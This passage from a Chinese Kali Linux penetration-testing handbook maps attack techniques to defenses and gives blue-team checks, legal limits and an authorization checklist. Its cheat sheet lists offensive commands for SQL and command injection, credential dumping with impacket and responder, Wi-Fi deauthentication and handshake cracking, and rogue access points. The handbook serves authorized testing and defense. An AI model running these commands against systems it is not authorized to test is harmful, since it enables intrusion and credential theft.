msf6> workspace add kali-lab
msf6> workspace kali-lab
msf6> set PAYLOAD ...
```

> 本机 `~/.msf4` 已存在且 `data/`、`modules/` 目录已初始化（2026-12-01 23:23 创建），可直接使用。

---

## 十一、防御方视角的对应清单

> 这是本手册最有价值的一段：**把每个攻击动作映射到一条防御措施**。

| 攻击动作 | 攻击工具 | 防御措施 | 检测信号 |
|---|---|---|---|
| 端口/服务扫描 | nmap | 关闭无用服务、边界 ACL、分区隔离 | 大量 SYN/UDP 探测、同一源多端口 |
| 目录爆破 | gobuster/ffuf | 关闭目录列表、限速、统一 404 响应 | 同一路径高频 404 |
| SQL 注入 | sqlmap | 参数化查询、最小权限 | 异常引号/布尔条件、数据库错误日志 |
| 命令注入 | commix | 无 shell 拼接、execve | 出现 `;`/`|`/`$()` 特征参数 |
| Web 漏洞扫描 | nikto/nuclei | WAF + 补丁 + 代码审计 | 特征 payload 高频 |
| 弱口令 | hydra/john | 强口令策略、MFA、锁定策略 | 同一账号多主机失败 |
| 哈希离线爆破 | hashcat | 加盐算法、Argon2、禁弱哈希 | 无（离线不可见，故必须前置） |
| AS-REP Roast | impacket | 关闭 Kerberos 预认证要求 | TGT 请求无预认证 |
| NTLM 中继 | responder/impacket | 禁用 NTLM、SMB 签名、LDAP 通道绑定 | LLMNR/NBT-NS 大量广播 |
| 横向移动 | impacket/netexec | 网络分段、admin 隔离 | 域账号在多主机认证 |
| 隧道/代理 | chisel/ssh -D | 出网白名单、代理审计 | 非常规端口+规律心跳 |
| MITM | bettercap/ettercap | HSTS + 全量根证书 + pinning | 证书链异常、EDR 告警 |
| 无线嗅探 | aircrack-ng | WPA3/强 PSK、隐藏 SSID 无效 | 无线控制器日志 |
| 持久化 | systemctl/cron | 变更管理、文件完整性监控(FIM) | 新增自启项 |
| 提权 | linpeas/GTFOBins | 最小 sudo、无 SUID 漏洞 | 异常 setuid 执行 |
| 凭据窃取 | responder/secretsdump | LSA 保护、Credential Guard | DCSync 事件日志 |
| 取证反制 | volatility | 内存镜像、日志远端集中 | 目标被 dump |

### 11.1 防守方最有性价比的五件事

如果只能做五件，做这五件：

1. **补丁管理** —— 修掉能被 `nuclei` 一把扫出来的漏洞
2. **关掉 NTLM、开 SMB 签名** —— 一招挡住 Zerologon 和整条 NTLM 中继链
3. **出网控制 + DNS 日志集中** —— 隧道和 C2 的主要出口
4. **最小权限 + MFA** —— 挡住口令喷洒和横向
5. **集中日志（认证日志 + 主机日志 + 流量元数据）** —— 没有日志，前四条全部无法验证

### 11.2 蓝队日常可复用的自查

```bash
# 每周例行（对公网资产）
nmap -sS -sV -p- --min-rate 500 <自有公网IP> | diff -u 上次结果 -
# 差异项必须有人认领

# 认证日志异常聚合
grep "Failed password" /var/log/auth.log | awk '{print $9}' | sort | uniq -c | sort -rn | head
# 同一源 IP 失败次数 Top 10
awk '/Failed password/{print $1}' /var/log/auth.log | sort | uniq -c | sort -rn | head

# 检查自身是否被开了后门账户
getent passwd | awk -F: '$3<1000 && $3>=1 {print}'   # 系统服务账号应全为 nologin/false
getent passwd | awk -F: '$7 !~ /(nologin|false)$/ {print}'

# 检查可疑计划任务
for f in /etc/crontab /etc/cron.d/* /var/spool/cron/crontabs/*; do [ -f "$f" ] && echo "== $f"; cat "$f"; done
```

---

## 十二、安全边界与法律红线

### 12.1 法律依据（概览）

- **中国**：《网络安全法》（2017）、《数据安全法》（2021）、《个人信息保护法》（2021）、《刑法》第 285 条「非法侵入计算机信息系统罪」、第 286 条「破坏计算机信息系统罪」、第 253 条「侵犯公民个人信息罪」。
- **美国**：Computer Fraud and Abuse Act（CFAA）、DTSA、州级计算机犯罪法。
- **欧盟**：各国刑法 + NIS2 + GDPR（第 34 条网络与信息安全）。
- **国际**：Budapest Convention（ cybercrime 框架）。

> 核心：**「技术上能做」与「法律上能做」是两件事。** 未授权访问不需要造成损害才构成犯罪 —— 仅仅「登录进去看了一眼里程碑」也可能已经构成犯罪。

### 12.2 自查清单（每次动手前问自己）

- [ ] 目标是我自己的，或有**书面**授权？
- [ ] 授权范围包含我**这次要用的具体技术**（含无线/社工/DoS）？
- [ ] 时间在授权窗口内？
- [ ] 我准备的所有 IP 都在资产清单里？（注意 CDN/云 IP 可能不在）
- [ ] 我不会造成**可用性损失**（不 DoS、不打满带宽、不改数据）？
- [ ] 我获取的数据会按约定加密保存并在结束后销毁？
- [ ] 我的所有操作有日志可追溯（这是自证清白的关键）？
- [ ] 发现了超出范围的高危问题，我**先报告**而不是继续深入？

### 12.3 明确不做的事（哪怕技术上很容易）

- 不扫描不属于我的任何公网 IP
- 不使用 Kali 生成的恶意样本（Ransomware、rootkit、worm）攻击任何系统 —— 包括「自己测一下」
- 不对真实个人做社工/钓鱼
- 不在生产系统上运行 `msfconsole` 的高影响 exploit（除非在靶场）
- 不做拒绝服务测试（除非合同明确写死并有专门窗口）
- 不把从测试中获得的凭据、哈希、数据带出靶场

---

## 十三、常用速查表

### 13.1 命令速查

```bash
# 信息收集
nmap -sn -PR <网段>                    # 主机发现
nmap -sS -sV -O -A -p- <TARGET>       # 全端口+服务+OS
nmap -p 445 --script=smb-enum-shares <TARGET>
gobuster dir -u <URL> -w <dict> -x php,txt --no-error
ffuf -u <URL>/FUZZ -w <dict> -fc 404
searchsploit <关键词>

# 利用
msfconsole -q -x "use <module>; set RHOSTS <T>; run"
sqlmap -u "<URL>" --batch --dbs --level=3
commix -u "<URL>" --batch
curl -x socks5h://127.0.0.1:1080 http://internal/

# 凭据
john --wordlist=<dict> hashes.txt && john --show hashes.txt
hashcat -m 100 hashes.txt <dict> && hashcat --show
impacket-GetUserSPN <DOM>/<u>:<p>@<DC> -dc-ip <DC>
impacket-secretsdump <DOM>/<u>:<p>@<DC>
sudo responder -I eth0 -A -v

# 提权
./linpeas.sh
find / -perm -4000 -type f 2>/dev/null
sudo -l

# 流量
sudo tshark -i eth0 -f "tcp port 80" -w cap.pcapng
tshark -r cap.pcapng -Y http.request -T fields -e http.host
sudo bettercap -eval "net.reveal"
mitmproxy --mode transparent

# 无线（★ 必须在物理机 + monitor 模式网卡上，见 7.1.1）
sudo airmon-ng check                      # 先测网卡能否注入
sudo airmon-ng start wlan0                # → wlan0mon
sudo airodump-ng wlan0mon                 # 被动扫描
sudo airodump-ng -w hand.pcapng --bssid <BSSID> --channel <CH> wlan0mon
sudo aireplay-ng -0 5 -a <BSSID> --ignore-negative-one wlan0mon   # deauth（需授权）
hcxpcapngtool -r hand.pcapng -o hand.22000
hashcat -m 22000 hand.22000 rockyou.txt   # 离线爆破
sudo aircrack-ng -w hand.pcapng -b <BSSID> wordlist.txt
sudo hostapd /tmp/hostapd.conf            # Rogue AP（书面授权场景）
sudo aireplay-ng --test wlan0mon          # 注入能力自测

# 应急
ss -tulpn
ls -l /proc/*/exe 2>/dev/null | grep deleted
lastb -20 | head
journalctl --since "-3d" | grep -iE "sudo|accepted|failed"

# 取证（现场保全）
sudo dd if=/proc/kcore of=mem.raw bs=1M status=progress   # 内存镜像（先于关机）
sudo ip link set eth0 down                 # 断网保活，不杀进程
sudo dd if=/dev/sdX of=disk.img bs=4M conv=sync,noerror status=progress
sha256sum mem.raw disk.img | tee SHA256SUMS

# 取证（磁盘分析）
mmls disk.img                              # 分区表
fsstat -o 2048 disk.img                    # 文件系统元数据
fls -r -o 2048 -p disk.img                # 递归列文件
fls -r -o 2048 -d disk.img                # 已删除文件
icat -o 2048 disk.img 12345 > out.file     # 按 inode 导出
fls -r -o 2048 -m body.txt disk.img       # 生成 bodyfile
mactime -b body.txt -d -t "2026-11-01 00:00:00" -T "2026-11-02 00:00:00"

# 取证（雕刻）
sudo bulk_extractor -o carved disk.img     # ★ 全面扫描 + 敏感信息 + 词表
foremost -t all -i disk.img -o carved2
sudo photorec disk.img
binwalk -e firmware.bin

# 取证（内存）
vol -f mem.raw windows.info
vol -f mem.raw windows.pstree
vol -f mem.raw windows.cmdline
vol -f mem.raw windows.netscan
vol -f mem.raw windows.malfind
vol -f mem.raw windows.psscan             # psscan 有而 pslist 无 = 入侵信号
vol -f mem.raw windows.clipboard
vol -f mem.raw linux.bash

# 反取证检测
cat /etc/ld.so.preload                     # 非空 = 最高优先级排查
sudo ausearch -m USER_AUTH --start recent
find / -xdev -type f -newermt "2026-11-01" ! -newermt "2026-11-02" -printf "%T+ %C+ %p\n"
awk -F: '$3==0 {print $1}' /etc/passwd

# 逆向
r2 -A ./target
> afl; pdf @ main; izz~http
strings -n 6 ./sample | grep -iE "password|secret|apikey"
checksec --file=./target
```

### 13.2 攻击链速记（六步）

```
1 侦察    nmap / dns / gobuster        → 知道有什么
2 扫描    nuclei / nikto / wpscan      → 知道哪里破了
3 取证    sqlmap / hydra / john        → 拿到凭据
4 提权    linpeas / GTFOBins / bloodhound → 拿到更高权限
5 横向    impacket / netexec / chisel  → 扩散
6 持久    systemd / cron / msf persist → 留下后门
```

**防守者要在这六步的每一步都设卡** —— 越早卡住成本越低。第六步才被发现 = 事故；第一步就拦下 = 一次告警。

### 13.3 Kali 日常维护

```bash
sudo apt update && sudo apt full-upgrade    # 滚动更新（建议每周一次）
sudo apt autoremove
apt-cache policy kali-linux-core            # 看当前元包版本
dpkg --audit                               # 检查 dpkg 状态
sudo apt clean                             # 清理缓存
```

⚠️ Kali 滚动更新的一个风险：**更新后工具行为可能变化**（参数改名、输出格式变化）。养成把关键脚本的输出做快照对比的习惯。

---

## 附：本手册的适用边界与免责

- 本手册所有命令**仅适用于**自有系统、CTF/靶场、或有明确书面授权的目标。
- 实际执行前，请用第 12.2 节的清单逐条确认。
- 若你在授权范围内做测试，建议同时启用第 11.1 节的五项防御自查 —— **攻守一体**才是这类知识的正确用法。
- 本机实测数据采集于 2026-12-02，Kali 滚动更新频繁，工具版本与清单会变，实际使用前用 `command -v <tool>` 复核。

**关联**：
2026-12-01-VLX-Seek项目分析（同批实验环境）↔ 2026-10-25-OpenClaw-VM升级操作手册-9.5跳板与doctor-fix报错复盘（Parallels 虚拟机运维）↔ 2026-11-28-OpenClaw恢复后自检与心跳巡检记录（环境巡检方法论）
